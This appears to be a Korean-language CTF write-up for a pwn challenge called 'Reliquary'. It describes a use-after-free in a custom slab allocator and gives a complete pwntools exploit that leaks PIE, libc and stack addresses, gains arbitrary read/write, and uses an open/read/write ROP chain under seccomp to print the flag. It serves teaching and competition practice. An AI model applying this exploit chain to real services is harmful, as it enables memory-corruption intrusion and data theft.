# BYPASS CTF 2026-27 Quals - [Pwn] Reliquary

| 분야 | 점수 | 풀이 |
|---|---|---|
| Pwn | 150 | 2026-12-27 06:09 KST |

### Description

> An old reliquary service still runs, cataloguing its relics long after the keepers abandoned it. One relic was never meant to leave the vault — retrieve it.
>
> `nc <server> 9101`

<br>

### Analysis

forge, inspect, reforge, discard 메뉴가 있는 바이너리이다.

보호 기법은 전부 켜져있다.

![보호 기법](img/01.png)

malloc 대신 `.bss`에 둔 0x30짜리 칸 256개를 직접 나눠주는 slab을 쓴다.

relic 하나가 구조체 `{next, size, ptr}` 한 칸과 데이터 한 칸을 가져간다.

discard를 보니 두 칸을 freelist에 넣기만 하고 슬롯 배열을 비우지 않는다.

UAF가 가능하다.

![discard](img/02.png)

discard한 relic을 다시 inspect해보니 첫 8바이트에 slab주소가 나왔다.

![UAF 누출](img/03.png)

seccomp 허용 목록에는 `execve`가 없고 `open`, `read`, `write`가 있다.

쉘 대신 파일을 읽어야한다.

<br>

### Exploit

freelist는 나중에 들어간 칸이 먼저 나온다.

discard 뒤에 다시 forge하면 새 데이터가 슬롯 0의 옛구조체 자리에 들어간다.

슬롯 1로 슬롯 0의 `size`와 `ptr`을 바꿀수 있으니 임의주소 읽기와 쓰기가 된다.

GOT에서 libc, `environ`에서 스택 주소를 구하고 main의 리턴 주소에 ROP를 썼다.

리턴 주소에 바로 쓰므로 canary는 읽어서 확인만하고 건드리지 않았다.

`close(0)`을 먼저 불러서 `open`이 돌려주는 fd를 0으로 맞췄다.

```python
forge(0x30,b'A'*0x30)            # 슬롯0: 구조체 slab0, 데이터 slab1
discard(0)
pie=u64(inspect(0,0x30)[:8])-0x40e0
log.success('PIE  %#x',pie); assert pie&0xfff==0
rel=lambda p,n: p64(0)+p64(n)+p64(p)
forge(0x18,rel(pie+0x3f88,8))    # 슬롯1: 구조체 slab1, 데이터 slab0(=슬롯0 구조체)
def rd(p,n): reforge(1,rel(p,n)); return inspect(0,n)
def wr(p,d): reforge(1,rel(p,len(d))); reforge(0,d)
libc.address=u64(inspect(0,8))-libc.sym.puts
log.success('libc %#x',libc.address); assert libc.address&0xfff==0
env=u64(rd(libc.sym.environ,8))
log.success('environ %#x',env)
base=env-0x400
st=rd(base,0x400)
# __libc_start_call_main의 call rax 다음 주소(첨부 libc 0x29d90)
off=st.find(p64(libc.address+0x29d90)); assert off>=0,'main ret 없음'
ret=base+off
canary=u64(rd(ret-0x40,8))
log.success('main ret %#x canary %#x',ret,canary); assert canary&0xff==0
# ...
def g(a): return next(libc.search(asm(a),executable=True))
rdi,rsi,rdx2=g('pop rdi;ret'),g('pop rsi;ret'),g('pop rdx;pop rbx;ret')
buf=pie+0x6000
def call(f,a=0,b=0,c=0): return p64(rdi)+p64(a)+p64(rsi)+p64(b)+p64(rdx2)+p64(c)+p64(0)+p64(f)
wr(buf,path+b'\0')
wr(buf+0x100,b'OPEN_FAILED'.ljust(0x20,b'.'))
rop =call(libc.sym.close,0)
rop+=call(libc.sym.open,buf,0,0)          # fd 0
rop+=call(libc.sym.read,0,buf+0x100,0x800)
rop+=call(libc.sym.write,1,buf+0x100,0x800)
rop+=call(libc.sym._exit,0)
wr(ret,rop)
io.send(b'5\n')
```

`forge`, `inspect`, `reforge`, `discard`는 메뉴 번호와 값을 보내는 함수이고, `libc`는 첨부된 libc, `path`는 읽을 파일 이름이다.

첨부된 ld와 libc로 로컬에서 먼저 돌려보고, `path`를 `flag.txt`로 해서 원격에 보내니 한번에 플래그가 나왔다.

```text
[+] PIE  0x5833d7a05000
[+] libc 0x792897fac000
[+] environ 0x7fffacf7c958
[+] main ret 0x7fffacf7c838 canary 0x4b7d6ef5bb1e3600
...
flag.txt => b'BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}\n'
```

flag is

***BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}***
